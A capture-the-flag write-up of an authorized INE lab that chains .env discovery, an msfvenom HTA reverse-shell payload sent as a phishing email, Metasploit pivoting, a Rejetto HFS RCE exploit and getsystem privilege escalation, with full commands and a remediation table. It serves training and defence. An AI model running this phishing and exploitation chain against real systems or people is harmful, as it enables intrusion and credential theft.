# ✉️ INE — Client-Side Attacks CTF 1

<div align="center">

[![Platform - INE](https://img.shields.io/badge/Platform-INE%20Security-0078D4?style=flat-square&logo=target)](https://ine.com/)
[![Track - eCPPT](https://img.shields.io/badge/Track-eCPPT%20Preparation-red?style=flat-square&logo=shield)](../../README.md)
[![Flags - 4/4](https://img.shields.io/badge/Flags%20Captured-4%20%2F%204-success?style=flat-square&logo=checkmarx)](./README.md)
[![MITRE ATT&CK](https://img.shields.io/badge/MITRE%20ATT%26CK-T1595%20%7C%20T1566.001%20%7C%20T1218.005%20%7C%20T1090%20%7C%20T1190%20%7C%20T1134-red?style=flat-square)](https://attack.mitre.org/)
[![CVSS v3.1](https://img.shields.io/badge/Max%20Severity-9.8%20(Critical)-critical?style=flat-square)](https://nvd.nist.gov/vuln-metrics/cvss/v3-calculator)

</div>

> **Author:** Amar P. (`0XAMAR`) · **Date:** 09 December 2026 · **Scope:** Authorized INE Skill Check Lab (`fintech.com`, `mail.server.local`, victim machine, `web.prod.local`)  
> **Note on Public Hygiene:** Literal lab flag hashes and `.env` secrets are redacted in public text (`[REDACTED — verified in lab evidence]`). All commands, outputs, and findings below are cross-checked against the original session screenshots.

---

## 📑 Table of Contents

- [1. Lab Overview & Attack Chain](#1-lab-overview--attack-chain)
  - [Environment & Observed Network Values](#environment--observed-network-values)
  - [MITRE ATT&CK® Enterprise Mapping](#mitre-attck-enterprise-mapping)
- [2. Task 1 — Identify an Exposed Internal Email Address on `fintech.com`](#2-task-1--identify-an-exposed-internal-email-address-on-fintechcom)
- [3. Task 2 — Phishing Attachment (`shell.hta`) & Victim Reverse Shell](#3-task-2--phishing-attachment-shellhta--victim-reverse-shell)
- [4. Task 3 — Pivot & Exploit Rejetto HFS 2.3m on `web.prod.local`](#4-task-3--pivot--exploit-rejetto-hfs-23m-on-webprodlocal)
- [5. Task 4 — Privilege Escalation to `NT AUTHORITY\SYSTEM` on `web.prod.local`](#5-task-4--privilege-escalation-to-nt-authoritysystem-on-webprodlocal)
- [6. Troubleshooting & eCPPT Field Reference](#6-troubleshooting--ecppt-field-reference)
- [7. Remediation & Defensive Hardening](#7-remediation--defensive-hardening)
- [8. Key Takeaways & Flags Summary](#8-key-takeaways--flags-summary)

---

## 1. Lab Overview & Attack Chain

The **Client-Side Attacks CTF 1** skill check chains web misconfiguration discovery, SMTP phishing with an HTA payload, Metasploit subnet pivoting (`route add` + `portfwd -R`), unauthenticated Rejetto HFS RCE (`CVE-2024-23692`), and Windows token-impersonation privilege escalation (`getsystem`).

```text
Kali Linux (eth1: 10.10.47.5 / 10.10.47.7)
  │
  ├─► [Task 1] nmap + nikto ──► http://fintech.com/.env
  │       └─► Exposes mail.server.local:25, techsupport@staff.fincorp.com, FLAG1
  │
  ├─► [Task 2] msfvenom (hta-psh -> shell.hta) + sendemail ──► mail.server.local:25
  │       └─► Victim executes shell.hta ─► Meterpreter Session 1 (10.5.26.55 / 10.5.21.189)
  │           └─► C:\Users\Administrator\Desktop\flag2.txt
  │
  ├─► [Task 3] route add 10.5.16.0/20 + portfwd add -R (8080)
  │       └─► portscan/tcp + http_version ─► 10.5.31.118:80 (HFS 2.3m)
  │           └─► exploit/windows/http/rejetto_hfs_rce_cve_2024_23692 (bind_tcp)
  │               └─► Meterpreter Session 2 (LOCAL SERVICE) ─► C:\flag3.txt
  │
  └─► [Task 4] getprivs (SeImpersonatePrivilege) -> getsystem (PrintSpooler Named Pipe)
          └─► NT AUTHORITY\SYSTEM ─► C:\Users\Administrator\Desktop\flag4.txt
```

### Environment & Observed Network Values

| Component | Observed Value (Dec 7 / Dec 9 Lab Sessions) |
|---|---|
| **Kali Attack Interface** | `10.10.47.5` (Dec 7) / `10.10.47.7` (Dec 9) |
| **Web Target (`fintech.com`)** | `10.5.29.243` (`22/tcp` OpenSSH 8.2p1, `80/tcp` Apache 2.4.41) |
| **Mail Server (`mail.server.local`)** | `10.5.26.176` (`25/tcp` SMTP) |
| **Victim Host** | `10.5.26.55` (Dec 7) / `10.5.21.189` (Dec 9) |
| **Internal Web Target (`web.prod.local`)** | `10.5.31.118` (`EC2AMAZ-A251FFF`, Windows Server 2022, HFS 2.3m on `80/tcp`) |

### MITRE ATT&CK® Enterprise Mapping

| Tactic | Technique ID | Technique Name | Observed Usage |
|---|---|---|---|
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | `nmap -sV -sC` and `nikto -h http://fintech.com` uncovering `/.env`. |
| **Initial Access** | `T1566.001` | Phishing: Spearphishing Attachment | Delivering `shell.hta` via `sendemail` to `techsupport@staff.fincorp.com`. |
| **Defense Evasion / Execution** | `T1218.005` | System Binary Proxy Execution: Mshta | Executing `hta-psh` payload on victim workstation to spawn Meterpreter. |
| **Command & Control** | `T1090.001` | Proxy: Internal Proxy | Metasploit `route add` + `portfwd add -R` relaying `FETCH_SRVHOST` traffic. |
| **Execution** | `T1190` | Exploit Public-Facing Application | Exploiting Rejetto HFS 2.3m (`CVE-2024-23692`) on `10.5.31.118:80`. |
| **Privilege Escalation** | `T1134.001` | Access Token Manipulation: Token Impersonation | `getsystem` technique 5 (Named Pipe Impersonation / PrintSpooler) to `SYSTEM`. |

---

## 2. Task 1 — Identify an Exposed Internal Email Address on `fintech.com`

Run Nmap and Nikto against `http://fintech.com`:

```bash
nmap -sV -sC fintech.com
nikto -h http://fintech.com
```

- Nmap identifies `22/tcp` (OpenSSH 8.2p1) and `80/tcp` (Apache 2.4.41, title `FinTech`).
- Nikto flags `/static/: Directory indexing found.` and `/.env: .env file found. The .env file may contain credentials.`

![Nikto scan discovering /.env on fintech.com](./Screenshot%202026-12-07%20121023.png)

Opening `http://fintech.com/.env` in Firefox exposes database credentials, internal API keys, SMTP configuration (`MAIL_HOST=mail.server.local`, `MAIL_PORT=25`), the internal email address **`techsupport@staff.fincorp.com`**, and **Flag 1** (`[REDACTED — verified in lab evidence]`).

![Exposed .env file disclosing techsupport@staff.fincorp.com and FLAG1](./Screenshot%202026-12-07%20121107.png)

---

## 3. Task 2 — Phishing Attachment (`shell.hta`) & Victim Reverse Shell

Generate an HTA-wrapped PowerShell Meterpreter payload (`hta-psh`) pointing to Kali's lab IP (`LHOST`) and port (`9999`):

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<KALI_ETH1_IP> LPORT=9999 -f hta-psh -o shell.hta
```

Start the matching `multi/handler` listener in `msfconsole`:

```text
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 10.10.47.5
set LPORT 9999
run
```

Send the phishing email with `shell.hta` attached to `techsupport@staff.fincorp.com` via `mail.server.local:25`:

```bash
sendemail -f test@test.com -t techsupport@staff.fincorp.com -a shell.hta -u "You have a message" -m "Please, run this to get 100$" -s mail.server.local:25
```

![Sending phishing email with shell.hta via sendemail](./Screenshot%202026-12-07%20124739.png)

Once the victim opens `shell.hta`, Meterpreter session 1 opens (`10.10.47.5:9999 -> 10.5.26.55:49830`). Navigating to `C:\Users\Administrator\Desktop` reveals `flag2.txt` (**Flag 2**: `[REDACTED — verified in lab evidence]`).

![Meterpreter session 1 retrieving flag2.txt from Administrator Desktop](./Screenshot%202026-12-07%20124813.png)

---

## 4. Task 3 — Pivot & Exploit Rejetto HFS 2.3m on `web.prod.local`

From the Meterpreter foothold (`10.5.21.189` in the Dec 9 session), add an internal Metasploit route for the `10.5.16.0/20` subnet (`255.255.240.0`) through Session 1, then scan `web.prod.local` (`10.5.31.118`):

```text
route add 10.5.16.0 255.255.240.0 1
route print

use auxiliary/scanner/portscan/tcp
set RHOSTS 10.5.31.118
set PORTS 1-10000
set THREADS 10
run
```

Open ports observed: `80/tcp`, `135/tcp`, `139/tcp`, `445/tcp`.

Fingerprint port `80` with `auxiliary/scanner/http/http_version`:
- `[+] 10.5.31.118:80 HFS 2.3m` (HttpFileServer 2.3m, vulnerable to **CVE-2024-23692**).

![Metasploit route add and internal port scan of 10.5.31.118](./Screenshot%202026-12-09%20131024.png)

Select `exploit/windows/http/rejetto_hfs_rce_cve_2024_23692` and verify vulnerability with `check`:

```text
use exploit/windows/http/rejetto_hfs_rce_cve_2024_23692
set RHOSTS 10.5.31.118
set TARGETURI /
check
```

Because `web.prod.local` is on an internal network that cannot connect back directly to Kali (`10.10.47.7`), use a **bind_tcp** payload (`cmd/windows/http/x64/meterpreter/bind_tcp`) and configure a **reverse port forward** on Session 1 so `web.prod.local` can fetch the staged `certutil` payload from the victim host (`10.5.21.189:8080`) back to Kali (`10.10.47.7:8080`):

```text
sessions -i 1
portfwd add -R -L 10.10.47.7 -l 8080 -p 8080
background
```

```text
set payload cmd/windows/http/x64/meterpreter/bind_tcp
set FETCH_SRVHOST 10.5.21.189
set FETCH_SRVPORT 8080
set LPORT 4444
run
```

Metasploit opens **Meterpreter session 2** (`10.5.21.189:51838 -> 10.5.31.118:4444 via session 1`) running as `NT AUTHORITY\LOCAL SERVICE` on `EC2AMAZ-A251FFF` (Windows Server 2022). Reading `C:/flag3.txt` yields **Flag 3** (`[REDACTED — verified in lab evidence]`).

![Reverse port forward setup on Meterpreter session 1](./Screenshot%202026-12-09%20131144.png)

![Meterpreter session 2 opened on web.prod.local via Rejetto HFS RCE](./Screenshot%202026-12-09%20131230.png)

---

## 5. Task 4 — Privilege Escalation to `NT AUTHORITY\SYSTEM` on `web.prod.local`

Check current identity and enabled Windows token privileges in Session 2:

```text
getuid
getprivs
```

`NT AUTHORITY\LOCAL SERVICE` holds **`SeImpersonatePrivilege`** and **`SeAssignPrimaryTokenPrivilege`**. Elevate to `SYSTEM` with `getsystem`:

```text
getsystem
getuid
ls C:/Users/Administrator/Desktop
cat C:/Users/Administrator/Desktop/flag4.txt
```

- `getsystem` succeeds via **technique 5 (Named Pipe Impersonation (PrintSpooler variant))**.
- `getuid` confirms `NT AUTHORITY\SYSTEM`.
- `cat C:/Users/Administrator/Desktop/flag4.txt` retrieves **Flag 4** (`[REDACTED — verified in lab evidence]`).

![Elevating to NT AUTHORITY\SYSTEM via getsystem and reading flag4.txt](./Screenshot%202026-12-09%20131306.png)

---

## 6. Troubleshooting & eCPPT Field Reference

| Symptom | Likely Cause | Fix |
|---|---|---|
| `shell.hta` never calls back | `LHOST` in `msfvenom` set to `eth0` (`10.1.0.x`) instead of lab `eth1` (`10.10.x.x`) | Check `ip a`, regenerate `shell.hta` with the `eth1` IP, and match `multi/handler` `LHOST`. |
| `portfwd add -R` says `Unknown command` | Typed at `msf6 >` prompt instead of inside `meterpreter >` | Run `sessions -i 1` first, then run `portfwd add -R ...` at the `meterpreter >` prompt. |
| `rejetto_hfs_rce_cve_2024_23692` fails on internal target | Using `reverse_tcp` or `FETCH_SRVHOST` pointing to unreachable Kali IP | Use `bind_tcp` payload, add `portfwd add -R` on pivot session, and set `FETCH_SRVHOST` to the pivot host IP. |

---

## 7. Remediation & Defensive Hardening

| Finding | CVSS v3.1 (Estimated) | Remediation |
|---|---|---|
| **Unauthenticated RCE in Rejetto HFS 2.3m (`CVE-2024-23692`)** | **9.8 (Critical)** | Upgrade Rejetto HFS to a patched release (`>= 2.4`), disable unnecessary HTTP file servers, and restrict internal admin ports. |
| **Exposed `.env` File (`fintech.com/.env`)** | **8.6 (High)** | Move `.env` outside the Apache document root or block dotfiles (`Require all denied` for `^\.`), and rotate all exposed DB/API keys. |
| **Unrestricted `.hta` Email Attachment Execution** | **8.0 (High)** | Block `.hta`, `.vbs`, and `.ps1` attachments at the mail gateway (`mail.server.local`), enforce SPF/DKIM/DMARC, and restrict `mshta.exe` via AppLocker/WDAC. |
| **Service Account `SeImpersonatePrivilege` Abuse** | **7.8 (High)** | Apply Windows security updates, disable Print Spooler where unneeded, and isolate service accounts from interactive/network-exposed services. |

---

## 8. Key Takeaways & Flags Summary

| Task | Target | Technique | Status |
|---|---|---|---|
| **Task 1** | `fintech.com` | `nikto` -> `/.env` disclosure (`techsupport@staff.fincorp.com`) | **Flag 1 Captured** (`[REDACTED]`) |
| **Task 2** | Victim Machine | `msfvenom` `hta-psh` (`shell.hta`) + `sendemail` | **Flag 2 Captured** (`[REDACTED]`) |
| **Task 3** | `web.prod.local` | `route add` + `portfwd -R` + Rejetto HFS `CVE-2024-23692` (`bind_tcp`) | **Flag 3 Captured** (`[REDACTED]`) |
| **Task 4** | `web.prod.local` | `SeImpersonatePrivilege` -> `getsystem` (PrintSpooler) | **Flag 4 Captured** (`[REDACTED]`) |
